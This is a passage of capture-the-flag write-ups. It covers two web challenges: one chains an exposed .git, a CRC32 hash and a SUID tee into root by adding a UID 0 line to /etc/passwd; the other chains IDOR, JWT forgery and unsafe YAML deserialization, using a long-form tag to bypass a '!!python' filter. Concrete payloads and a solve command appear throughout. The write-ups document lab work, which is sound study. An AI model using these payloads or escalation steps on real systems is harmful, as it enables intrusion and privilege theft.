A web portal that exposes its `.git` directory. Reconstructing the repository leaks the Go source and SQLite database; a weak CRC32 password hash gives login; the authenticated `/run` route executes arbitrary bash; and a SUID `/usr/bin/tee` in the container turns that into root and the flag at `/root/flag.txt`.

## 2. Vulnerability or weakness

- Exposed `/.git` — full source and `data/app.db` recoverable.
- Passwords stored as CRC32 hashes — trivially preimage-able (any string with the matching CRC32 logs in).
- Authenticated `/run` route executes arbitrary bash.
- SUID `/usr/bin/tee` in the container — a direct root escalation path.

## 3. Exploitation or flag-recovery process

1. Fetch `/.git/HEAD`, `/.git/index`, the commit object, trees, and blobs to reconstruct the source.
2. Read `data/app.db`: `danikeo|7c5e6ea3`.
3. Generate a 14-byte password whose CRC32 is `7c5e6ea3`.
4. Log in with `Accept: application/json` to receive a bearer token.
5. Use `/run` for command execution and identify SUID `/usr/bin/tee`.
6. Append a temporary UID 0 account to `/etc/passwd`, `su` to it, and read `/root/flag.txt`.

## 4. Proof and final flag

```
MPTC{h3_d0esnt_kn0w_1t_y3t_that_i_left_a_backd00r}
```

## 5. Complete attack/recovery chain

```
/.git exposed → rebuild repo → app.db → danikeo CRC32 hash 7c5e6ea3
  → CRC32 preimage password → bearer token
  → /run arbitrary bash → find SUID tee
  → append UID 0 user to /etc/passwd → su → cat /root/flag.txt → flag
```

## 6. Reproduction

```bash
python3 FinalRound/Web/Chall/SecureEnough/solve.py --target http://54.151.159.120:8880
```

## 7. Tools used

- `python3` (`solve.py`)
- git object reconstruction (manual / scripted)

## 8. Lessons learned

- CRC32 is not a password hash — any preimage authenticates, no need to recover the original password.
- SUID `tee` is a quiet root primitive: appending to root-owned files (`/etc/passwd`) is enough.

## 9. Verification notes

Artifact-supported: the writeup records the flag verbatim and `solve.py` is on disk. The remote CTFd target is an expired session.

---

---
title: "YamalBio"
ctf: "CNCC 2026 — Final Round"
date: 2026-08-17
category: Web
difficulty: unknown
points: null
flag_format: "MPTC{...}"
author: "unknown"
verification_status: "partial"
---

# YamalBio

## 1. What the challenge actually is

A FastAPI/Uvicorn news/bio application with a Strawberry-style GraphQL endpoint at `/graphql`, targeted at `http://192.168.1.128:5000` — a local dev-instance address. The documented chain is IDOR → JWT forgery → GraphQL BFLA → unsafe YAML deserialization → file read.

## 2. Initial inspection and reconnaissance

The landing page exposes API usage in client JavaScript:

- `GET /api/bio` returns the public YAML bio.
- `POST /api/signup` and `POST /api/login` create/login users.
- `GET/PATCH /api/users/{user_id}` reads/updates a profile.
- `POST /graphql` has `submitBio` and hidden `commitBio` mutations.
- `GET /openapi.json` confirms the REST routes.

Common paths checked and not useful: `/robots.txt`, `/sitemap.xml`, `/docs`, `/redoc`, `/.env`, `/app.py`, `/main.py`, `/static/`.

## 3. Vulnerability or weakness

- **Broken object-level authorization (BOLA/IDOR)** on `GET /api/users/{id}` — any user's token can read other users.
- **JWT forgery** — user objects leak their `sign_key`, allowing HS256 tokens to be forged for privileged accounts.
- **Broken function-level authorization** — privileged GraphQL mutations reachable with a forged token.
- **Unsafe YAML deserialization** in `commitBio` — the filter blocks the literal `!!python` tag but not the equivalent long-form `!<tag:yaml.org,2002:python/object/apply:...>`; the instance allowlists `builtins.open` and `builtins.next`, which nest into an arbitrary file read.

## 4. Exploitation or flag-recovery process

1. Sign up and log in as a normal user. The JWT payload contains `user_id`, `name`, and `sign_key`.
2. Via BOLA on `GET /api/users/{id}`, users `1` and `2` have `can_edit_yaml_bio: true` and leak their `sign_key`:

   ```json
   {"id":1,"name":"scout_1","can_edit_yaml_bio":true,"sign_key":"bf66627cf6a568c3ca6146efa37bf11b"}
   ```

3. Forge an HS256 JWT for `scout_1` using the leaked `sign_key`.
4. GraphQL introspection shows the privileged mutations:

   ```graphql
   mutation SubmitBio($payload: String!) {
     submitBio(payload: $payload) { id status message }
   }

   mutation {
     commitBio(submissionId: 6) { status message }
   }
   ```

5. `commitBio` unsafely deserializes YAML. The long-form tag bypasses the `!!python` filter; nesting the allowlisted `builtins.open` and `builtins.next` reads the first line of the flag file:

   ```yaml
   flag2: !<tag:yaml.org,2002:python/object/apply:builtins.next> [!<tag:yaml.org,2002:python/object/apply:builtins.open> ["C:/Users/Jamal/Workspaces/dev/ctf-final/challenges/yaml/flag.txt"]]
   ```

   The file content is serialized back into the public bio and is readable via `/api/bio`.

## 5. Proof and final flag

**The flag was never archived.** The writeup's final `/api/bio` output records:

```yaml
flag2: CTF{y4ml_d3s3r1aliz4ti0n_m33ts_gr4phql_bfla}
```

That value is a `CTF{...}`-format flag, not `MPTC{...}` — and it was read from a Windows dev path (`C:/Users/Jamal/Workspaces/dev/ctf-final/...`) on a private-IP target (`192.168.1.128`), i.e. the challenge author's local dev instance. No `MPTC{...}` flag for this challenge exists anywhere on disk; the real competition flag was never captured or recorded.

## 6. Complete attack/recovery chain

```
signup/login → JWT with sign_key
  → BOLA GET /api/users/1 → leak scout_1 sign_key
  → forge HS256 JWT
  → GraphQL submitBio + commitBio (BFLA)
  → long-form YAML python/object/apply tag bypass → open()+next() file read
  → flag serialized into /api/bio
```

## 7. Reproduction

The target is an expired dev instance; `FinalRound/Web/Chall/YamalBio/solve.py` is on disk. The recorded requests above document the chain.

## 8. Tools used

- HTTP client (`curl` / browser devtools against client JS)
- GraphQL introspection
- `python3` (`solve.py`)

## 9. Lessons learned

- Filters matching the literal `!!python` tag miss the equivalent long-form `!<tag:yaml.org,2002:python/object/apply:...>` — test both spellings.
- Leaked per-user `sign_key` values turn an IDOR into full identity forgery.

## 10. Verification notes

Partial. The exploit chain is well documented with concrete evidence (leaked user JSON, payload, final bio output), but the only flag on disk is a `CTF{...}` value from a local dev instance, not the competition's `MPTC{...}` flag. The real flag was never archived.
